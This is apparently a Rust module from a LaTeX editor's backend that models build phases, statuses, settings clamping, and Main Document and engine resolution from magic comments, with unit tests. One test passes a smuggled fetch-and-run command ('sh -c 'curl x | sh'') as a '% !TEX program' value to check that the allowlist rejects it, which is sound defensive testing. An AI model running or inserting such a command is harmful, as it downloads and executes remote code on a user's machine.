//! Build model (TRD §5, BACKEND_SCHEMA §2): the lifecycle of one Build, the
//! Project's Build settings and how the Main Document and engine of a Build
//! are resolved. Pure: the scheduler that applies the policy lives in the
//! application layer.

use crate::magic::{self, Engine};
use crate::paths::PathError;

/// Who asked for the Build (`build.trigger`).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Trigger {
    Manual,
    Auto,
}

impl Trigger {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Manual => "manual",
            Self::Auto => "auto",
        }
    }
}

/// The running phases of a Build (TRD §5 state diagram), in order.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum Phase {
    Preparing,
    Running,
    Validating,
}

impl Phase {
    /// Phases only move forward: preparing → running → validating.
    pub fn can_advance_to(self, next: Phase) -> bool {
        next > self
    }
}

/// How a Build ended, as reported by its executor.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Outcome {
    Succeeded,
    /// `error_code` is an `AppError` code (`TIMEOUT`, `TOOL_FAILED`…), kept in
    /// `build.error_code`. `tool` names the tool that is missing or could not
    /// run (`latexmk`, the engine, `biber`…) for `TOOL_MISSING`/`TOOL_FAILED`;
    /// `None` when the document itself has errors.
    Failed {
        error_code: String,
        tool: Option<String>,
    },
    Canceled,
}

impl Outcome {
    /// A failure not tied to a tool.
    pub fn failed(error_code: impl Into<String>) -> Self {
        Self::Failed {
            error_code: error_code.into(),
            tool: None,
        }
    }

    /// `tool` is missing or could not run.
    pub fn tool_failed(error_code: impl Into<String>, tool: impl Into<String>) -> Self {
        Self::Failed {
            error_code: error_code.into(),
            tool: Some(tool.into()),
        }
    }
}

/// Durable statuses of the `build` table. `queued` and `canceling` are runtime
/// states and never stored; `interrupted` is written by the startup sweep (M4-05).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Status {
    Preparing,
    Running,
    Validating,
    Succeeded,
    Failed,
    Canceled,
    Interrupted,
}

impl Status {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::Preparing => "preparing",
            Self::Running => "running",
            Self::Validating => "validating",
            Self::Succeeded => "succeeded",
            Self::Failed => "failed",
            Self::Canceled => "canceled",
            Self::Interrupted => "interrupted",
        }
    }

    pub fn is_terminal(self) -> bool {
        !matches!(self, Self::Preparing | Self::Running | Self::Validating)
    }

    pub fn of_phase(p: Phase) -> Self {
        match p {
            Phase::Preparing => Self::Preparing,
            Phase::Running => Self::Running,
            Phase::Validating => Self::Validating,
        }
    }

    pub fn of_outcome(o: &Outcome) -> Self {
        match o {
            Outcome::Succeeded => Self::Succeeded,
            Outcome::Failed { .. } => Self::Failed,
            Outcome::Canceled => Self::Canceled,
        }
    }
}

pub const DEBOUNCE_MS_MIN: u32 = 300;
pub const DEBOUNCE_MS_MAX: u32 = 3000;
pub const DEBOUNCE_MS_DEFAULT: u32 = 800;
pub const TIMEOUT_SECONDS_MIN: u32 = 30;
pub const TIMEOUT_SECONDS_MAX: u32 = 600;
pub const TIMEOUT_SECONDS_DEFAULT: u32 = 120;

/// Per-Project Build settings (`project_settings`). Restricted shell-escape is
/// part of Trust (ADR-0015) and changes only through `project_set_trust`.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct BuildSettings {
    pub engine: Engine,
    /// Stored preference; effective only with Trust (see [`BuildSettings::auto_build_effective`]).
    pub auto_build: bool,
    pub auto_save: bool,
    pub debounce_ms: u32,
    pub timeout_seconds: u32,
}

impl Default for BuildSettings {
    fn default() -> Self {
        Self {
            engine: Engine::Pdflatex,
            auto_build: true,
            auto_save: false,
            debounce_ms: DEBOUNCE_MS_DEFAULT,
            timeout_seconds: TIMEOUT_SECONDS_DEFAULT,
        }
    }
}

/// A partial update; `None` keeps the current value. Numbers are clamped into range.
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct BuildSettingsChange {
    pub engine: Option<Engine>,
    pub auto_build: Option<bool>,
    pub auto_save: Option<bool>,
    pub debounce_ms: Option<u32>,
    pub timeout_seconds: Option<u32>,
}

impl BuildSettings {
    pub fn apply(self, c: BuildSettingsChange) -> BuildSettings {
        BuildSettings {
            engine: c.engine.unwrap_or(self.engine),
            auto_build: c.auto_build.unwrap_or(self.auto_build),
            auto_save: c.auto_save.unwrap_or(self.auto_save),
            debounce_ms: c.debounce_ms.unwrap_or(self.debounce_ms),
            timeout_seconds: c.timeout_seconds.unwrap_or(self.timeout_seconds),
        }
        .sanitized()
    }

    /// Clamps the numbers into their ranges (the table's CHECK constraints).
    pub fn sanitized(self) -> BuildSettings {
        BuildSettings {
            debounce_ms: self.debounce_ms.clamp(DEBOUNCE_MS_MIN, DEBOUNCE_MS_MAX),
            timeout_seconds: self
                .timeout_seconds
                .clamp(TIMEOUT_SECONDS_MIN, TIMEOUT_SECONDS_MAX),
            ..self
        }
    }

    /// Automatic Builds run only in a trusted Project (BACKEND_SCHEMA §2).
    pub fn auto_build_effective(self, trusted: bool) -> bool {
        self.auto_build && trusted
    }
}

/// Where the Main Document of a Build came from.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum MainSource {
    /// `% !TEX root` of the active file; it becomes the active Main Document.
    Magic,
    /// The Project's active Main Document (`project_settings.root_tex`).
    Configured,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ResolveError {
    /// Neither a `% !TEX root` nor a configured Main Document: the user must choose one.
    NoMainDocument,
    /// `% !TEX root` names a path outside the Project Folder or an invalid one.
    InvalidRoot(PathError),
}

/// Resolves the Main Document to build. `active` is the active file's path and
/// its leading text (where magic comments live). Owner decision (M4-01): without
/// `% !TEX root` in the active file, the configured Main Document is built, not
/// the active file. Existence on disk is checked by the caller.
pub fn resolve_main(
    active: Option<(&str, &str)>,
    configured: Option<&str>,
) -> Result<(String, MainSource), ResolveError> {
    if let Some((path, text)) = active
        && magic::is_tex_source(path)
        && let Some(root) = magic::root_of(path, text)
    {
        return root
            .map(|r| (r, MainSource::Magic))
            .map_err(ResolveError::InvalidRoot);
    }
    configured
        .map(|c| (c.to_owned(), MainSource::Configured))
        .ok_or(ResolveError::NoMainDocument)
}

/// The engine of a Build: `% !TEX program` of the Main Document when it names
/// an allowed engine, otherwise the Project's engine. A value outside the
/// allowlist is returned so it can be reported; it is never executed.
pub fn resolve_engine(main_text: &str, configured: Engine) -> (Engine, Option<String>) {
    let m = magic::parse(main_text);
    (
        m.program.unwrap_or(configured),
        m.rejected_program.map(|p| p.chars().take(80).collect()),
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn settings_clamp_and_keep_unchanged_fields() {
        let s = BuildSettings::default();
        assert_eq!(
            (
                s.engine,
                s.auto_build,
                s.auto_save,
                s.debounce_ms,
                s.timeout_seconds
            ),
            (Engine::Pdflatex, true, false, 800, 120)
        );
        let low = s.apply(BuildSettingsChange {
            debounce_ms: Some(0),
            timeout_seconds: Some(1),
            ..Default::default()
        });
        assert_eq!((low.debounce_ms, low.timeout_seconds), (300, 30));
        let high = s.apply(BuildSettingsChange {
            debounce_ms: Some(u32::MAX),
            timeout_seconds: Some(10_000),
            engine: Some(Engine::Lualatex),
            ..Default::default()
        });
        assert_eq!(
            (
                high.debounce_ms,
                high.timeout_seconds,
                high.engine,
                high.auto_build
            ),
            (3000, 600, Engine::Lualatex, true)
        );
        assert!(
            !s.auto_build_effective(false),
            "no automatic Builds without Trust"
        );
        assert!(s.auto_build_effective(true));
    }

    #[test]
    fn phases_only_move_forward_and_statuses_are_durable_names() {
        assert!(Phase::Preparing.can_advance_to(Phase::Running));
        assert!(Phase::Running.can_advance_to(Phase::Validating));
        assert!(!Phase::Validating.can_advance_to(Phase::Running));
        assert!(!Phase::Running.can_advance_to(Phase::Running));
        assert_eq!(Status::of_phase(Phase::Validating).as_str(), "validating");
        assert!(Status::of_outcome(&Outcome::Canceled).is_terminal());
        assert!(!Status::Running.is_terminal());
        assert_eq!(Status::Interrupted.as_str(), "interrupted");
    }

    #[test]
    fn magic_root_wins_otherwise_the_configured_main_document() {
        // Root in a parent directory, written without the extension.
        assert_eq!(
            resolve_main(
                Some(("chapters/intro.tex", "% !TEX root = ../main\n")),
                Some("other.tex")
            ),
            Ok(("main.tex".into(), MainSource::Magic))
        );
        // The Main Document itself lives in a subdirectory.
        assert_eq!(
            resolve_main(
                Some(("thesis/chapters/a.tex", "%!TEX root=../thesis.tex\n")),
                None
            ),
            Ok(("thesis/thesis.tex".into(), MainSource::Magic))
        );
        assert_eq!(
            resolve_main(Some(("intro.tex", "% !TEX root = sub/dir/book.tex")), None),
            Ok(("sub/dir/book.tex".into(), MainSource::Magic))
        );
        // Owner decision: no root comment → the configured Main Document, not the active file.
        assert_eq!(
            resolve_main(
                Some(("chapters/intro.tex", "\\section{Intro}")),
                Some("main.tex")
            ),
            Ok(("main.tex".into(), MainSource::Configured))
        );
        assert_eq!(
            resolve_main(
                Some(("refs.bib", "% !TEX root = other.tex")),
                Some("main.tex")
            ),
            Ok(("main.tex".into(), MainSource::Configured)),
            "only TeX sources carry magic comments"
        );
        assert_eq!(
            resolve_main(
                Some(("a.tex", "% !TEX root = ../../x.tex")),
                Some("main.tex")
            ),
            Err(ResolveError::InvalidRoot(PathError::ParentDir))
        );
        assert_eq!(
            resolve_main(Some(("a.tex", "text")), None),
            Err(ResolveError::NoMainDocument)
        );
        assert_eq!(resolve_main(None, None), Err(ResolveError::NoMainDocument));
    }

    #[test]
    fn program_is_accepted_only_from_the_allowlist() {
        assert_eq!(
            resolve_engine("% !TEX program = xelatex\n", Engine::Pdflatex),
            (Engine::Xelatex, None)
        );
        assert_eq!(
            resolve_engine("% !TEX TS-program = LuaLaTeX\n", Engine::Pdflatex),
            (Engine::Lualatex, None)
        );
        assert_eq!(
            resolve_engine("% !TEX program = sh -c 'curl x | sh'\n", Engine::Xelatex),
            (Engine::Xelatex, Some("sh -c 'curl x | sh'".into())),
            "rejected: reported and ignored"
        );
        assert_eq!(
            resolve_engine("\\documentclass{article}", Engine::Lualatex),
            (Engine::Lualatex, None)
        );
    }
}
